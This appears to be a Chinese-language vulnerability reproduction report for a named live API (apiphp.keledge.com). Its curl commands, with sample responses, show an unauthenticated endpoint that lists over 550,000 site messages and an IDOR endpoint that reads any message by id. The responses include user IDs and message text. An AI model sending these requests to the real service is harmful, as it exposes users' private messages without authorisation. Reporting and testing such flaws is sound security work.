# keledge apiphp message/list 非预期泄露 + message/detail IDOR

## 前置条件
- 无需任何登录态 / Cookie / 签名 / Token
- 目标：https://apiphp.keledge.com

## 复现

### 1) 批量泄露全平台站内消息
```bash
curl -s "https://apiphp.keledge.com/v1/api/message/list"
```
响应：
```
HTTP 200
{"Success":true,"Code":200,"Data":{"RecordCount":557830,"ItemList":[{"Id":7246429956169793536,"Title":"通知","Contents":"恭喜您，您荐购的《走进新时代·生态文明篇（汉藏对照）》图书，学校已购买，快去查看吧！","ToUserId":7218933032193884160,...}]}}
```

### 2) detail 无鉴权按 id 读取任意消息（IDOR）
```bash
curl -s "https://apiphp.keledge.com/v1/api/message/detail?id=7246429956169793536"
```
响应：
```
HTTP 200
{"Success":true,"Data":{"Id":7246429956169793536,"Contents":"...","ToUserId":7218933032193884160,"UserId":...,"IsSystem":false}}
```

## 判据
- list：HTTP 200 且 body 含 "Success":true + Data.RecordCount（55万+）+ ItemList[].Contents / ToUserId
- detail：HTTP 200 且 Data 含 Contents / ToUserId / UserId，凭 id 可读任意消息

## 失败常见原因
- 接口已下线或补上鉴权 → 401/403
- id 不存在 → Success:false